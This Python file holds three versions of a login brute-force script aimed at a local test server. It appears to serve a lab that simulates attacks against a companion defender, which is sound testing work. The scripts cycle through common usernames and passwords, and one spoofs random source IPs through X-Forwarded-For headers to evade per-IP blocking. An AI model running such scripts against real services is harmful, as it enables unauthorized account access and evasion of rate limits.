'''import requests
import time
import random

url = "http://127.0.0.1:5000/login"

usernames = ["admin", "user", "test", "guest"]
passwords = ["123", "admin", "pass", "password", "test", "letmein"]

# Generate random IPs for simulation
base_ips = ["127.0.0.", "192.168.1.", "10.0.0."]
ips = [f"{random.choice(base_ips)}{random.randint(1, 254)}" for _ in range(20)]

print("Starting attack simulation...")

while True:
    ip = random.choice(ips)
    username = random.choice(usernames)
    password = random.choice(passwords)

    data = {"username": username, "password": password}
    
    try:
        # Send request with fake header to simulate IP
        headers = {"X-Forwarded-For": ip}
        r = requests.post(url, data=data, headers=headers)
        print(f"{ip} | {username}:{password} → {r.status_code}")
    except Exception as e:
        print("Error:", e)
    
    # Random delay between 0.3–1.0s to simulate natural login attempts
    time.sleep(random.uniform(0.3,1.0))
import requests
import time
import os

url = "http://127.0.0.1:5000/login"
usernames = ["admin", "user", "test"]
passwords = ["123", "admin", "pass", "password", "test"]
BLOCKLIST_PATH = "defender/blocked_ips.txt"

print("🚀 Starting attack simulation... Press CTRL+C to stop.")

while True:
    # Read blocked IPs fresh each loop
    if os.path.exists(BLOCKLIST_PATH):
        with open(BLOCKLIST_PATH) as f:
            blocked_ips = set(line.strip() for line in f if line.strip())
    else:
        blocked_ips = set()

    for username in usernames:
        for password in passwords:
            # Always send the request; we just check what the server returns
            data = {"username": username, "password": password}
            try:
                r = requests.post(url, data=data)
                status = r.status_code
                print(f"{username}:{password} → {status}")
            except Exception as e:
                print("Error:", e)
            time.sleep(0.5)'''
import requests
import time

url = "http://127.0.0.1:5000/login"
usernames = ["admin", "user", "test"]
passwords = ["123", "admin", "pass", "password", "test"]

print("🚀 Starting continuous attack... Press CTRL+C to stop.")

while True:
    for username in usernames:
        for password in passwords:
            data = {"username": username, "password": password}
            try:
                r = requests.post(url, data=data, timeout=5)
                print(f"{username}:{password} → {r.status_code}")
            except Exception as e:
                print("Error:", e)
            time.sleep(0.5)
